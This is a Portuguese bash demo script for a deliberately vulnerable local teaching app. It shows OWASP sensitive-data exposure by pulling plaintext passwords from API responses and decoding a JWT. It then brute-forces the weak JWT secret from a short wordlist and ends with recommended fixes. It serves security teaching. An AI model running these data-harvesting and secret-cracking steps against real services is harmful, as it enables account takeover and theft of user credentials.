#!/usr/bin/env bash
# Demonstração de Exposição de Dados Sensíveis — OWASP A02
# Vulnerabilidade V4: senhas em plaintext no banco e nas respostas da API
# Vulnerabilidade V6: JWT com segredo fraco e sem expiração
set -euo pipefail

BASE_URL="http://localhost:8001"

sep() { echo -e "\n\033[1;33m─── $* ───\033[0m\n"; }

sep "1. GET /usuarios/1 — senha exposta na resposta sem autenticação"
curl -s "$BASE_URL/usuarios/1" | python3 -m json.tool

sep "2. GET /admin/usuarios — senhas de TODOS os usuários expostas"
curl -s "$BASE_URL/admin/usuarios" | python3 -m json.tool

sep "3. POST /auth/login — senha retornada mesmo na resposta de login bem-sucedido"
echo "Login como joao.silva:"
curl -s -X POST "$BASE_URL/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username": "joao.silva", "password": "pizza123"}' | python3 -m json.tool

sep "4. JWT fraco — decodificando o token sem conhecer o segredo"
echo "O payload do JWT é apenas Base64 — qualquer pessoa pode ler sem validar a assinatura:"
TOKEN=$(curl -s -X POST "$BASE_URL/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username": "joao.silva", "password": "pizza123"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")
echo "Token: $TOKEN"
echo ""
PAYLOAD=$(echo "$TOKEN" | cut -d. -f2 | python3 -c "
import sys, base64, json
seg = sys.stdin.read().strip()
pad = seg + '=' * (4 - len(seg) % 4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(pad)), indent=2))
")
echo "Payload decodificado:"
echo "$PAYLOAD"
echo ""
echo "Nota: o payload não contém 'exp' → token não expira nunca."

sep "5. JWT fraco — quebrando o segredo por força bruta"
echo "O segredo é 'secret' — qualquer wordlist básica quebraria:"
python3 - <<'EOF'
import jwt, sys

token_response = __import__('subprocess').run(
    ['curl', '-s', '-X', 'POST', 'http://localhost:8001/auth/login',
     '-H', 'Content-Type: application/json',
     '-d', '{"username": "joao.silva", "password": "pizza123"}'],
    capture_output=True, text=True
)
import json
token = json.loads(token_response.stdout)['token']

senhas_comuns = ["123456", "password", "secret", "chave", "mykey", "supersecret"]
for s in senhas_comuns:
    try:
        payload = jwt.decode(token, s, algorithms=["HS256"])
        print(f"SEGREDO ENCONTRADO: '{s}'")
        print(f"Payload: {payload}")
        break
    except jwt.InvalidSignatureError:
        print(f"  Tentativa '{s}' → falhou")
    except Exception as e:
        print(f"  Erro: {e}")
EOF

sep "Resultado"
echo "Dados sensíveis expostos em múltiplos pontos:"
echo "  - Senhas em plaintext no banco e nas respostas HTTP"
echo "  - JWT sem expiração permite uso indefinido de tokens vazados"
echo "  - Segredo JWT fraco é quebrável por força bruta offline"
echo ""
echo "Correções:"
echo "  V4: usar bcrypt/argon2 para armazenar senhas; nunca retorná-las na resposta"
echo "  V6: usar segredo de 256+ bits via secrets.token_hex(32) em variável de ambiente"
echo "      adicionar 'exp': datetime.utcnow() + timedelta(hours=1) no payload do JWT"
